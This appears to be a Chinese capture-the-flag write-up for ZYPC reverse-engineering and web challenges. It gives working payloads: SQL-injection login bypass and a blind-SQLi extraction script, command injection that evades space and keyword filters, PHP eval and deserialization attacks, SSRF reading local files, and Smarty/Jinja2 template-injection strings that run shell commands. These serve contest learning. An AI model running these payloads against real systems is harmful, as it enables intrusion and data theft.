考察知识点：ida基础，信息获取

---

#### >>py打包与z3约束求解

> 附件：challenge.exe，readme.txt

readme.txt给出了提示：

> 是3.8版本，许多的约束条件在一起，是一个解决问题的好办法

首先将得到的exe解包，反编译为（应该）看得懂的.py文件。

首先去网上找dalao写的解包程序，命名为`pyinstxtractor.py`,并复制以下代码（来源：[Python反编译教程(exe转py) 适用于目前最新的3.13_python3.13反编译-CSDN博客](https://blog.csdn.net/qq_43320309/article/details/147844686)）:

```text
我省略了喵~
```

解包完成在同一文件夹生成了一个名叫`challenge.exe_extracted`文件夹,打开后有一堆文件,目标文件是其中的<font color="#F381A5">明显带有作者风格的.pyc文件</font>,也就是`challenge.pyc`.

下一步,将.pyc文件反编译为.py文件,在网上找一个反编译网站[在线Python pyc文件编译与反编译](https://www.lddgo.net/string/pyc-compile-decompile),成功后得到反编译后的.py文件:

```py
# Source Generated with Decompyle++
# File: challenge.pyc (Python 3.8)

import sys


def check(flag):
    if len(flag) != 27:
        return False
    if not None.startswith('ZYPC{') or flag.endswith('}'):
        return False
    content = None[5:26]
    target = [
        269,
        85,
        217,
        158,
        253,
        75,
        247,
        159,
        206,
        151,
        186,
        161,
        134,
        183,
        187,
        192,
        200,
        168,
        217,
        197,
        71]

    try:
        for i in range(19):
            val = (ord(content[i]) * 2 - ord(content[i + 1])) + ord(content[i + 2])
            if val != target[i]:
                pass
            return False
        if ord(content[19]) + ord(content[20]) != target[19]:
            pass
    finally:
        return False
        if ord(content[20]) ^ 55 != target[20]:
            pass
        return False
    except Exception:
    return False

else:
return True


def main():
    print('Welcome to ZYPC! Please input your flag: ')
    user_input = input().strip()
    if check(user_input):
        print('Correct! You got it!')
    else:
        print('Wrong flag. Try again!')


if __name__ == '__main__':
    main()
```

上面代码的主要逻辑是:通过多个约束条件限制输入,通过与`target`数组内的数据比对判断是否通过.逻辑的主体在check()函数中,分别将几处判断规定为`约束1`,`约束2`,`约束3`,根据提示使用`z3约束求解器`求解.

z3约束可以理解为解方程的过程,导入z3库,使用库函数实现约束并求解.

于是编写以下程序:

```python
#对照
# try:
#     # 对于0-18的内容，val=×2-【后一位】+【后第二位】，且需要等于target
#     # 记为约束1
#     for i in range(19):
#         val = (ord(content[i]) * 2 - ord(content[i + 1])) + ord(content[i + 2])
#         if val != target[i]:#反编译的问题：应该是不满足条件才return
#             pass
#         return False
#/*改一下吧--
#         if val != target[i]:
#               return False*/
#     #约束2
#     if ord(content[19]) + ord(content[20]) != target[19]:
#         pass
# finally:
#     return False
#     #约束3
#     if ord(content[20]) ^ 55 != target[20]:
#         pass
#     return False
# except Exception:
# return False
# else:
# return True

from z3 import *

# target数组
target = [
        269,
        85,
        217,
        158,
        253,
        75,
        247,
        159,
        206,
        151,
        186,
        161,
        134,
        183,
        187,
        192,
        200,
        168,
        217,
        197,
        71]

content = [BitVec(f'c_{i}', 8) for i in range(21)]#BitVec类型的8位二进制可以直接异或操作，同时可以约束数字0—255
solver = Solver()
# 约束1：
for i in range(19):
    val = (content[i] * 2 - content[i + 1]) + content[i + 2]
    solver.add(val == target[i])

# 约束2：
solver.add(content[19] + content[20] == target[19])

# 约束3:
solver.add((content[20] ^ 55) == target[20])

# 添加可打印字符约束（ai太聪明了你知道吧）
for i in range(21):
    solver.add(content[i] >= 32)
    solver.add(content[i] <= 126)

# 求解
if solver.check() == sat:#satisfiable
    model = solver.model()
    flag_content = ''.join([chr(model[content[i]].as_long()) for i in range(21)])#.as_long是z3库里面的
    full_flag = 'ZYPC{' + flag_content + '}'
    print(f"{full_flag}")
```

总结下来过程大致为:

设置未知量及其类型->solve()求解开始->多个solve.add()判断->solve.check()计算是否满足条件->输出flag

输出在这：

```flag
ZYPC{g0od_5tUdY_D@Y_daY_Up}
```

考察知识点:py解包,z3求解,反编译程序的理解

---

## <font color="#286EAF">web部分</font>

### **——week1——**

#### >>HTTP

> web入门第一题，先学习一下 **HTTP 请求要素**

根据提示，在Apifox中打开网址，提示`用 GET 请求传参 name=newstar`,在`GET`一栏分别将参数名和参数值填上;提示`POST 请求应该传参 password=ctf`,在body栏的x-www-form-urlencoded中提交表单;提示`Cookie 应该设置 identity=player`,按照要求在cookie栏中设置;提示`浏览器是 Br0wser，User-Agent 可以改成这个`,在Headers栏中设置;提示`我好像是从 zypc 官网 http://zypc.xupt.edu.cn/ 进来的，Referer 记录了这个`,在body栏中设置;提示`有本地用户可以访问，X-Forwarded-For 应该是 127.0.0.1`,也在body栏中设置;最后得到flag:

```flag
zypc{a0b4fa79-8c49-4562-876c-ac210e97bcde}
```

考察知识点:http请求要素

---

#### >>校园教务后台

> 因为1=1，2=2，所以3=3。~~我在胡言乱语什么~~

进入是一个登录界面，在不知道任何信息的情况下，选择欺骗后台，实现**sql注入**绕过后台进入网页内部。

百度一下可以知道基本的流程~

>SQL注入是一种常见的网络攻击手段，攻击者通过在输入字段中插入恶意SQL代码，操控数据库执行未经授权的操作
>
>攻击者首先识别应用程序中可能存在SQL注入漏洞的输入点，例如登录表单、搜索框或URL参数等。
>
>在识别输入点后，攻击者构造恶意SQL语句。例如，通过输入*' OR '1'='1*，可以绕过身份验证，获取敏感数据。
>
>数据库接收到恶意SQL语句后，直接执行这些代码。攻击者可以利用此漏洞获取数据库信息、修改数据，甚至删除表结构。
>
>执行后的结果通常会返回给攻击者，从而泄露敏感信息或导致数据库破坏。

拿一个后台的sql代码看看：

```php
$sql = "SELECT * FROM users WHERE username='$username' AND password='$password'";
```

~~好像有点看不懂~~下面是我的理解：

在username=’后面是我需要输入的**用户名（admin）**，而`'OR`可以直接插入`$username`,导致` username='$username'`一栏变成`username = ''OR -- -'`,直接跳过`''`,进入`OR`判断,而`--`可以注释掉后面的**约束条件!**于是实现了绕过判断条件直接判断`'1'=1`返回<font color="green">TRUE</font>!

同时也印证了这里的sql注入类型是**字符串型**

这里输入的用户名是`' oR 1=1 -- -`,密码随便填。

于是得到flag:

```text
zypc{89c969a8-192d-4cf1-adb0-362aadb6ed3a}
```

考察知识点:sql注入（登录绕过）

---

#### >>俄罗斯方块

> 不就是很简单的俄罗斯方块吗，什么叫需要拿下一亿分？

在控制台输入score,发现返回了当前获得的分数,于是尝试修改当前分数`score=100000000`,加载后跳到一个奇怪的页面:

```php
<?php
if ($_SERVER['REQUEST_METHOD'] !== 'POST' || ($_POST['score'] ?? null) !== '100000000') {
    http_response_code(403);
    exit('403');
}

highlight_file(__FILE__);
@eval($_POST['code'] ?? '');
```

大致就是如果想要访问内部环境就需要在post score=100000000的同时&上一个想要执行的命令,这里先尝试一下想法是否可行:

```php
score=100000000&code=system('whoami');
```

页面上成功显示:

```text
www-data
```

貌似可行.这时候需要尝试找到flag所在的地方并读取它.先查看同级文件:

```php
score=100000000&code=system('ls -la');
```

输出:

```php
total 28 drwxr-xr-x 1 root root 4096 Aug 15 06:17 . drwxr-xr-x 1 root root 4096 Aug 5 00:23 .. -rw-r--r-- 1 root root 13000 Aug 23 07:44 index.html -rw-r--r-- 1 root root 200 Aug 23 07:44 yeeeeep.php
```

好像没啥,于是查看上级目录:

```php
score=100000000&code=system('ls -la /');
```

输出:

```php
total 64 drwxr-xr-x 1 root root 4096 Aug 26 17:35 . drwxr-xr-x 1 root root 4096 Aug 26 17:35 .. -rwxr-xr-x 1 root root 0 Aug 26 17:35 .dockerenv lrwxrwxrwx 1 root root 7 Jul 4 09:05 bin -> usr/bin drwxr-xr-x 2 root root 4096 Jul 4 09:05 boot drwxr-xr-x 5 root root 340 Aug 26 17:35 dev drwxr-xr-x 1 root root 4096 Aug 26 17:35 etc -r--r--r-- 1 root root 43 Aug 26 17:35 flag drwxr-xr-x 2 root root 4096 Jul 4 09:05 home lrwxrwxrwx 1 root root 7 Jul 4 09:05 lib -> usr/lib lrwxrwxrwx 1 root root 9 Jul 4 09:05 lib64 -> usr/lib64 drwxr-xr-x 2 root root 4096 Aug 3 00:00 media drwxr-xr-x 2 root root 4096 Aug 3 00:00 mnt drwxr-xr-x 2 root root 4096 Aug 3 00:00 opt dr-xr-xr-x 397 root root 0 Aug 26 17:35 proc drwx------ 2 root root 4096 Aug 3 00:00 root drwxr-xr-x 1 root root 4096 Aug 5 00:30 run lrwxrwxrwx 1 root root 8 Jul 4 09:05 sbin -> usr/sbin drwxr-xr-x 2 root root 4096 Aug 3 00:00 srv dr-xr-xr-x 13 root root 0 Aug 25 02:42 sys drwxrwxrwt 2 root root 4096 Aug 3 00:00 tmp drwxr-xr-x 1 root root 4096 Aug 3 00:00 usr drwxr-xr-x 1 root root 4096 Aug 5 00:23 var
```

找到了!第四行终于出现了一个flag,表示**flag文件就在根目录下**

于是查看flag:

```php
score=100000000&code=system('cat /flag');
```

输出flag:

```text
zypc{815c9ffa-1045-4660-a962-65a155505b48}
```

夺旗成功~

考察知识点:php代码审计,逻辑绕过

---

#### >>安慰一下

> 附件：part1.txt、part2.txt

两个文本文档内容都属于**JSFuck语言**，大致是一种只用几个抽象的符号（如[()]等等）实现对于JavaScript代码的混淆，本质上是可以作为js代码读取的。part1.txt是正常的jsfuck，而part2.txt属于变种的JSFuck(**emoji/kaomoji 混淆**),动用不属于自己的力量(?)解析一下两个文本：

本质上是**输出**`console.log('zypc{l00k4l1k3_ch4r')`和`console.log('4ct3rs_4r3_tr1cky}`,~~一语双关令人忍俊不禁~~

于是flag即为————

```text
zypc{l00k4l1k3_ch4rct3rs_4r3_tr1cky}
```

考察知识点：JSFuck代码审计、console指令的意义

---

#### >>流光焰火

>夏夜特别展演已经开始。在公开页面之外，似乎还留着运营人员的交接痕迹。

> [!important]
>
> 夏夜特别展演已经开始。在公开页面之外，似乎还留着运营人员的交接痕迹。

~~看烟花欸~~根据提示的"交接痕迹",应该是一个<font color="red">git泄露</font>题.先用dirsearch查看一番：

![image-20260829193725409](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260829193725409.png)

发现有一个login.php文件，进去后发现是一个登录口：

![image-20260829193820389](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260829193820389.png)

尝试寻找账号和口令，于是使用githack查看git仓库：

![image-20260829194642557](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260829194642557.png)

下载了仓库中的文件，查看一下，发现`handoff.txt`文件中有所需的账号和口令:

```text
流光焰火 · 原版运营交接记录

上线检查期间，运营台仍使用未公开入口：
  https://liuguang.local/login.php

值班账号：T00k1
临时口令：b1647e12b64b8f0b1dd1a0a67841f3e1

公开页面不要添加入口。该记录保留在 Git 仓库中供值班人员查阅。

```

进入运营台，如下：

![image-20260829194921998](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260829194921998.png)

在f12的网络中可以看到操作系统：

![image-20260829195054518](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260829195054518.png)

是linux的debian，说明操作台可以使用linux命令。

先尝试遍历一共有多少目录：

![image-20260829195347301](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260829195347301.png)

发现应该有5层，然后尝试遍历是否有flag文件（或是flag.txt等等）

![image-20260829195437132](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260829195437132.png)

于是flag就是——

```text
zypc{1b539953-d744-44a1-b8ed-9178e99e3bfc}
```

考察知识点：git泄露，linux基础，目录遍历

补充：为什么是etc/passwd?

运营台的系统不是完整的linux系统，他限制只能够读取文件，而我们的目的是先查看文件再读取所需的文件。在linux根目录下的etc文件夹的passwd文件，是**记录所有用户基本信息的核心配置文件**。因此可以找到根目录的位置，再逐层寻找flag。

当然，写完后发现也不一定要用这个......

---

#### >>我...回来了？

> 奇怪？怎么又回到比赛平台了。~~应该不会真有人想攻击比赛平台吧~~

经典的302重定向，在不满足条件的情况下重新跳转回去。

通过`curl -v`来查看真正指向地方:

![image-20260829192431572](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260829192431572.png)

发现指向一个zypc.php的文件，去看看：

好吧看不到，重新查看一下响应：

![image-20260829192628343](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260829192628343.png)

找到啦~简单来说就是由于302重定向导致看不到响应，也就看不到响应头`X-flag`.

```text
zypc{20b2e75a-2f62-434b-8983-8ede37192e19}
```

考察知识点:302重定向,请求与相应

---

#### >>世界上最好的语言

> 本关考察你对 php 语言特性的理解

直接一个雷霆代码：

```php
<?php
highlight_file(__FILE__);

$a = $_GET['a'] ?? '';
$b = $_GET['b'] ?? '';
if ($a !== $b && md5($a) == md5($b)) {
    echo '<p> 不错，那接下来呢 </p>';
    $input = $_POST['input'] ?? '';
    $point = 0;
    switch ((int) $input) {
        case 0:
            if(!preg_match('/\D/i', $input)) {
                die('你知道什么是正则表达式吗');
            } 
            else {
                $point += 1;
            }
        case 2:
            if(!preg_match('/[^A-Z]/', $input)) {
                die('你知道什么是正则表达式吗');
            }
            else {
                $point += 1;
            }
        case 3:
            if(!preg_match('/^o{5,}k$/', $input)) {
                die('你知道什么是正则表达式吗');
            }
            else {
                $point += 1;
            }
        default:
            if($point == 3){
                echo htmlspecialchars(trim(file_get_contents('/flag')), ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
            }
            else {
                die('你的分不够');
            }
    }
} else {
    echo '<p> 你知道php关于比较的语言特性吗 </p>';
}
你知道php关于比较的语言特性吗
```

从上到下：

定义两个字符串a和b，要求a不等于b（强）且md5（a）对于md5（b）（弱）。

<font color="red">这里涉及到一个php中md5弱类型比较的特性：传入一个字符串，如果转换后开头为`0e......`,md5会自动识别为**科学计数法**,即识别到0*e的多少多少次方=`0`,导致**两个字符串在严格不相等的情况下实现哈希值的不严格相等**(?)</font>

找到两个例子:

```php
md5("240610708") = "0e462097431906509019562988736854"
md5("QNKCDZO")   = "0e830400451993494058024219903391"
//这么输入：/?a=240610708&b=QNKCDZO
```

使用get方法后进入if:

类似与c语言中的`switch`,这里得到flag的前提是point=3,从上到下观察,条件是三个正则表达式.

- case1条件:匹配**非数字**(就是没有数字)

- case2条件:/[A-Z]/是匹配大写字母,加上^后反转(就是不要大写字母)

- case3条件:这里的^表示匹配第一个字符,但是由于后边有`{5,}`表示o要重复5次;$匹配字符串的结尾,加上前面的k**会匹配最后一个字符为k**

综上,只需要满足case3就好了(上当了?!),post一个input=oooook就好了啦(会自动转换为字符串)

在hackbar中执行,得到:

![image-20260829191708980](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260829191708980.png)

flag就是————

```text
zypc{9b4bd11f-07e5-4101-b8d1-f295c280a988}
```

考察知识点：php基础，以及什么是正则表达式？

---

#### >>showflag

> show show 你的 flag

进入实例,出题人把**php源码**展示出来如下:

```php
<?php
$flag = file_get_contents("/flag");
class ShowFlag {
    public $show = false;

    public function __destruct() {
        if ($this->show) {
            echo $GLOBALS['flag'];
        }
    }
}

highlight_file(__FILE__);

$payload = $_GET["data_ZYPC.CTF"];
if (isset($payload)) {
    unserialize($payload);
} else {
    echo "上传类型不对哦";
}
?>
上传类型不对哦
```

下面按照阅读顺序解释代码:

$flag读取了flag文件中的字符串,下面是类`ShowFlag`的属性:`show`:flase,还有**魔术方法**`__destruct()`函数.明显这里我们的目的就是想办法在触发函数的同时将show的值改为true,通过if后echo出flag.

定义了`payload`的值为get方法得到的`data_ZYPC.CTF`变量的值,这里注意到**变量一般不会包含`.`等符号**,这里埋下一个坑点.

`isset`方法可以判断payload是否成功被赋值,通过if后将payload进行`unserialize`(反序列化),同时触发__destruct().

~~但事实上一直卡在了上传类型不对~~在通过万能的因特网检索后,发现一个php语言的特性(来源:[谈一谈PHP中关于非法参数名传参问题_php非法传参-CSDN博客](https://blog.csdn.net/mochu7777777/article/details/115050295)):

![屏幕截图 2026-08-29 184531](C:\Users\Administrator\Desktop\屏幕截图 2026-08-29 184531.png)

(少女祈祷中......)

此前一直使用`/?data_ZYPC.CTF=`都是错的!非法的字符只会被转换为`_`,因此后台读取到的应该是`/?data_ZYPC_CTF=`

在了解了相关特性后,真正的变量应该这么写:`/?data[ZYPC.CTF=`

然后是序列化的字符串，需要先重新定义一下类的属性：

![image-20260829185346212](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260829185346212.png)

运行得到：

```text
O:8:"ShowFlag":1:{s:4:"show";b:1;}
```

于是使用get方法在url中传入：

```text
/?data[ZYPC.CTF=O:8:"ShowFlag":1:{s:4:"show";b:1;}
```

得到flag：

```text
zypc{fdf1d6c9-158f-4bad-ad68-ad6dc25bad50}
```

考察知识点：php反序列化，php变量名特性

---

#### >>邮电淘器

> 你👉上线了线上交易平台，看看你能买得起什么
>
> > 希望能通过这个靶场让你熟练掌握**抓包**

打开可以看到一个类似淘宝的购物网站，根据提示只需花<font color="red">999淘币</font>就可以买下flag！

初始有5块钱，0淘币，而充值系统的兑换比例为**5rmb换1淘币**，~~尝试打赏无果~~只能从兑换淘币入手。

打开**BurpSuite**准备**抓包**，在内置浏览器中打开实例，打开**拦截**，在淘币充值界面兑换1淘币，捕获一条请求：

```http
POST /api/exchange HTTP/1.1
Host: ctf.zypc.xupt.edu.cn:50743
Content-Length: 34
Accept-Language: zh-CN,zh;q=0.9
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36
Content-Type: application/json
Accept: */*
Origin: http://ctf.zypc.xupt.edu.cn:50743
Referer: http://ctf.zypc.xupt.edu.cn:50743/
Accept-Encoding: gzip, deflate, br
Cookie: session=eyJjYXNoX2NlbnRzIjo1MDAsInRhb2JpX2JhbGFuY2UiOjB9.apKz_Q.HNHPtvZwKaKVbddqs3bFYIjk-ZY
Connection: keep-alive

{"amount":"5.00","taobi_amount":1}
```

`{"amount":"5.00","taobi_amount":1}`一条说明兑换请求为5rmb->1淘币,我们尝试修改taobi_amount数值为`999`,放行:

![image-20260829183208792](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260829183208792.png)

然后买下flag：

![image-20260829183240174](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260829183240174.png)

所以flag为~

```text
zypc{4bf830fc-0d31-46af-a025-520f7b7dfeb8}
```

考察知识点：抓包基础

---

### **——week2——**

#### >>Ping测试

>嘻嘻，来试试失败多少次才能成功吧，我会记录下来的哦~

网页可以通过ping一下ip来测试网速，明显提示我们掺点私货进去。

在正常的ip127.0.0.1入手，尝试添加&，&&，|等测试，如下：

![image-20260902221952494](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260902221952494.png)

发现可以正常输出，是一类**系统命令注入**的web安全漏洞。查看文件：

输入

```text
127.0.0.1|ls
```

输出asset和index.php文件，继续输入：

```text
127.0.0.1|ls /
```

发现waf了，原来是**空格**被ban了~~（怎么这么坏）~~

于是尝试：

```text
127.0.0.1|ls${IFS}/
```

得到了：

![image-20260902222619552](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260902222619552.png)

位于/目录下所有的文件，其中就有flag！

在查看flag的途中，发现flag和cat都被ban了~~（怎么这么坏）~~

于是输入：

```text
127.0.0.1|ca\t${IFS}/fl"a"g
```

查看/目录下的flag文件，结果是假的？！

不慌，现在来查看所有文件，其中就包括**隐藏文件**！输入：

```text
127.0.0.1|ls${IFS}-la
```

没显示全......

```text
127.0.0.1|ls${IFS}-la${IFS}/
```

输出：

```text
total 68
drwxr-xr-x   1 root root 4096 Sep  2 14:01 .
drwxr-xr-x   1 root root 4096 Sep  2 14:01 ..
drwxr-xr-x   2 root root 4096 Sep  2 14:01 .05605247311603276131185878834268
-rwxr-xr-x   1 root root    0 Sep  2 14:01 .dockerenv
lrwxrwxrwx   1 root root    7 Jul  4 09:05 bin -> usr/bin
drwxr-xr-x   2 root root 4096 Jul  4 09:05 boot
drwxr-xr-x   5 root root  340 Sep  2 14:01 dev
drwxr-xr-x   1 root root 4096 Sep  2 14:01 etc
-r--r--r--   1 root root   66 Sep  2 14:01 flag
drwxr-xr-x   2 root root 4096 Jul  4 09:05 home
lrwxrwxrwx   1 root root    7 Jul  4 09:05 lib -> usr/lib
lrwxrwxrwx   1 root root    9 Jul  4 09:05 lib64 -> usr/lib64
drwxr-xr-x   2 root root 4096 Aug  3 00:00 media
drwxr-xr-x   2 root root 4096 Aug  3 00:00 mnt
drwxr-xr-x   2 root root 4096 Aug  3 00:00 opt
dr-xr-xr-x 488 root root    0 Sep  2 14:01 proc
drwx------   2 root root 4096 Aug  3 00:00 root
drwxr-xr-x   1 root root 4096 Aug  5 00:30 run
lrwxrwxrwx   1 root root    8 Jul  4 09:05 sbin -> usr/sbin
drwxr-xr-x   2 root root 4096 Aug  3 00:00 srv
dr-xr-xr-x  13 root root    0 Aug 25 02:42 sys
drwxrwxrwt   1 root root 4096 Sep  2 14:01 tmp
drwxr-xr-x   1 root root 4096 Aug  3 00:00 usr
drwxr-xr-x   1 root root 4096 Aug  5 00:23 var
```

好像脱离一个奇怪的文件，bing一下，可以得到：

![image-20260902223540092](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260902223540092.png)

吾去，汝不早言！直接打开！

```text
127.0.0.1|ls${IFS}-la${IFS}/.15492604710424104446809423843257
```

太长了......用**通配符**试一试

```text
127.0.0.1|ls${IFS}-la${IFS}/*
```

咋报错了？尝试直接读取：

```text
127.0.0.1|head${IFS}/.0*/*（中间退了一下文件咋还变了）
```

居然是flag吗？！

```text
zypc{513e765e-41ef-425e-b86e-8cc8c97ef582}
```

考察知识点：linux命令注入

---

#### >>校园教务后台_Revenge

> 明明我已经是管理员了，为什么不给我flag，sql注入不是这样的，我不接受

有了前一次的经验，先尝试一下上次的套路：

```sql
1'or '1'='1'-- -
```

***返回:true***

看来不打算直接给我，也没有任何**回显位**提供反馈，同时提示是sql注入题型，很大可能是**布尔盲注**

查询数据库中有关的表等数据,先查看**表的数量**:

```sql
1' or (select count(*) from information_schema.tables where table_schema=database())=1-- -
```

***返回:false***

注:`COUNT(*)`：这个用法会返回表中的总行数，包括所有的列，即使列值为NULL也会被计数。

通过系统表`nformation_schema.tables`查询本数据库(database()),将数字改为2返回true,说明表的数量为2

于是开始提取表名,先得到表名的长度,再得到表名.首先是表1:

```sql
1'or (length((select table_name from information_schema.tables where table_schema=database() limit 0,1))=4)-- -
```

> [!warning]
>
> 这里不能少()!多加一层括号可以强制内部括号的内容先执行,再将结果传递给`length`判断!所以以后写长语句也要养成好习惯(认真)
>
> 这里使用`limit`限制截取第一个表的名字

得到表1名长度为4,然后是表1名(同样省略过程,以下不在备注):

```mysql
1' or ((select table_name from information_schema.tables where table_schema=database() limit 0,1)='flag')-- -
```

其次是表内容的**长度**:

```sql
1' or (length((select flag from flag limit 0,1))=42)-- -
```

还有列的长度和名字:

```sql
1' or (length((select column_name from information_schema.columns where table_name='flag' limit 0,1))=4)-- -
```

一样的话太好了喵

然后是访问flag表,尝试通过~~暴力~~**二分查找**来得到表flag中列flag的具体内容.

首先是flag的长度,从常见的长度开始猜:

```sql
1' or (length((select flag from flag limit 0,1))=42)-- -
```

得到**长度42**,然后就是通过制作脚本自动爆破出flag的内容.

```python
import requests

url = "http://ctf.zypc.xupt.edu.cn:50441/"

def inject(payload):
    data = {"username": payload, "password": "123"}
    r = requests.post(url, data=data)
    return "身份认证成功" in r.text//验证成功，返回true

flag = ""

for i in range(1, 50):
    l, r = 32, 126//重置l和r
    while l < r://进入二分查找
        mid = (l + r) // 2
        if inject(f"1' or ascii(substr((select flag from flag limit 0,1),{i},1))>{mid}-- -"):
            l = mid + 1
        else:
            r = mid
    flag += chr(l)
    print(flag)
```

运行得到flag~(真的很慢)

```text
zypc{6f2598cf-8856-4a61-9e9b-28aa45aba5ba}
```

考察知识点：sql布尔盲注，二分查找算法

以下是~~没用的东西~~

于是打算先得到**数据库的长度**，便于后面猜测**数据库的名字**。于是输入：

```sql
1' or length(database())<10-- -
```

***返回：false***

输入：

```sql
1' or length(database())<20-- -
```

***返回：true***

最后锁定在`length(database())=14`，然后是名字,通过`substr()`截取字符串:

```sql
1'or substr(database(),1,1)='c'-- -
```

如上省略若干步骤,得到:

```sql
1'or substr(database(),1,14)='campus_revenge'-- -
```

***返回:true***

---

#### >>会说话的汤姆猫

>告诉 Tom 你在想什么。

页面有一个对话框,汤姆猫会复述你的话,但有一种漏洞——**服务端模板注入（ssti）**，根据服务器使用的模板不同而使用不同的漏洞挖掘到信息。

先输入`${1+1}`判断是否属于ssti漏洞，返回：`$2`

再根据下图判断模板类型:

![image-20260907142015491](C:\Users\Administrator\Desktop\笔记 博客\ctf\assets\image-20260907142015491.png)

输入`a{*676767*}b`,输出`ab`,判断模板类型为**Smarty**.星号包裹的内容被注释掉了.

什么是Smarty?百度百科这么说:

>[Smarty](https://baike.baidu.com/item/Smarty/7270424?fromModule=lemma_inlink)是由Monte Ohrt和Andrei Zmievski使用[PHP](https://baike.baidu.com/item/PHP/9337?fromModule=lemma_inlink)语言开发的。其开发初衷是为了实现PHP程序员与美工（前端设计）的分离，便于多人协作开发，使程序员改变程序逻辑不影响页面设计，美工修改页面也不影响程序逻辑

也就是说,Smarty模板可以使用php语言进行系统的操作.

首先是尝试system指令:

```smarty
{php}system('whoami');{/php}
```

没有得到想要的结果.可能php被禁用了.

换一种方法?

```smarty
{system('whoami')}
```

输出:

```text
喵～ www-data
```

系统访问成功,然后是查看有什么文件(吸取教训把隐藏文件顺便显示出来):

```smarty
{system('ls -la')}
```

输出:

```bash
喵～ total 20 
drwxr-xr-x 1 root root 4096 Aug 30 14:54 . 
drwxr-xr-x 1 root root 4096 Aug 30 14:29 .. 
drwxr-xr-x 3 root root 4096 Aug 30 14:27 assets 
-rw-r--r-- 1 root root 5806 Aug 30 14:54 index.php
```

发现好像没有什么,于是从根目录开始找起:

```smarty
{system('ls -la /')}
```

输出:

```bash
喵～ total 68 
drwxr-xr-x 1 root root 4096 Sep 7 06:06 . 
drwxr-xr-x 1 root root 4096 Sep 7 06:06 .. 
-rwxr-xr-x 1 root root 0 Sep 7 06:06 .dockerenv 
lrwxrwxrwx 1 root root 7 Jul 4 09:05 bin -> usr/bin 
drwxr-xr-x 2 root root 4096 Jul 4 09:05 boot 
drwxr-xr-x 5 root root 340 Sep 7 06:06 dev 
drwxr-xr-x 1 root root 4096 Sep 7 06:06 etc 
-r--r--r-- 1 root root 43 Sep 7 06:06 flag 
drwxr-xr-x 2 root root 4096 Jul 4 09:05 home 
lrwxrwxrwx 1 root root 7 Jul 4 09:05 lib -> usr/lib 
lrwxrwxrwx 1 root root 9 Jul 4 09:05 lib64 -> usr/lib64 
drwxr-xr-x 2 root root 4096 Aug 3 00:00 media 
drwxr-xr-x 2 root root 4096 Aug 3 00:00 mnt 
drwxr-xr-x 2 root root 4096 Aug 3 00:00 opt 
dr-xr-xr-x 410 root root 0 Sep 7 06:06 proc 
drwx------ 2 root root 4096 Aug 3 00:00 root 
drwxr-xr-x 1 root root 4096 Aug 5 00:30 run 
lrwxrwxrwx 1 root root 8 Jul 4 09:05 sbin -> usr/sbin 
drwxr-xr-x 2 root root 4096 Aug 3 00:00 srv 
dr-xr-xr-x 13 root root 0 Aug 25 02:42 sys 
drwxrwxrwt 2 root root 4096 Aug 3 00:00 tmp 
drwxr-xr-x 1 root root 4096 Aug 3 00:00 usr 
drwxr-xr-x 1 root root 4096 Aug 5 00:23 var
```

发现flag,于是读取flag:

```smarty
{system('cat /flag')}
```

输出flag~

```text
喵～ zypc{9a295cc1-c348-4729-bb1a-037c27166a89}
```

考察知识点:服务端模板注入,linux系统指令

参考：[SSTI模板注入详细总结及WAF绕过_fenjing ssti-CSDN博客](https://blog.csdn.net/2301_76690905/article/details/134257483),[Smarty模板引擎_百度百科](https://baike.baidu.com/item/Smarty模板引擎/9328504#1)

#### >>账户管理系统

>你知道**curl**吗，你知道他会诱发哪些漏洞吗， 你能找出漏洞吗

进入容器，是一个登录系统，提供了注册渠道，先注册一下

在注册的界面提供了读取**头像url**的窗口，输入一个网址，点击查看头像即可跳转。这里可以怀疑可以直接进入服务段读取文件。

输入：`file:///flag`读取/flag文件,读取得到flag:

```text
zypc{3dc1332a-2e7c-4ee5-a4f4-d2b4145eca15}
```

考察知识点：ssrf服务端请求伪造

参考：[SSRF漏洞原理攻击与防御(超详细总结)-CSDN博客](https://blog.csdn.net/qq_43378996/article/details/124050308)

---

### **——week3——**

#### >>会说话的汤姆猫_Revenge

>汤姆换上了新的内核，再次告诉 Tom 你在想什么。

这题同样按照[>>会说话的汤姆猫](####>>会说话的汤姆猫)的流程，检查ssti的模板类型，再进一步判断为**jinja2内核**。

接下来是尝试运行系统指令，这就需要先查询到能够进行系统操作的指令的**索引**。

使用`''`进入,通过`__class__`获取空字符串的类，返回字符串类型，然后再返回一个元组（包含类及其所有父类），索引[1]定位到object类型,然后通过`__subclasses__`输出所有的子类,而这些子类根据前面的元组(object)输出所有的类名,如下:

```jinja2
{{ ''.__class__.__mro__[1].__subclasses__() }}
```

输出一个特长的列表，下面截取部分，同时定位到

![image-20260908201658187](C:\Users\Administrator\Desktop\笔记 博客\ctf\assets\image-20260908201658187.png)

索引[155]的`os._wrap_close`类,可用于提供os模块,用于**执行系统指令**.

如下:

```jinja2
{{''.__class__.__mro__.__subclasses__()[155].__ini__.globals__['system']('whoami')}}
```

<font size='10'>但是貌似不行</font>

老天爷托梦给我，在**过滤不那么严格的**情况下，可以直接通过全局对象来实现系统指令的执行，如：config，self等，如下：

```jinja2
{{ config.__class__.__init__.__globals__['os'].popen('whoami').read() }}
```

**成功返回理想值**，于是基于上次的经验，推测这次的flag也放在根目录下，于是输入：

```jinja2
{{ config.__class__.__init__.__globals__['os'].popen('cat /flag').read() }}
```

返回了flag：

```text
zypc{8e342788-6d58-47da-8237-b56ed553abfd}
```

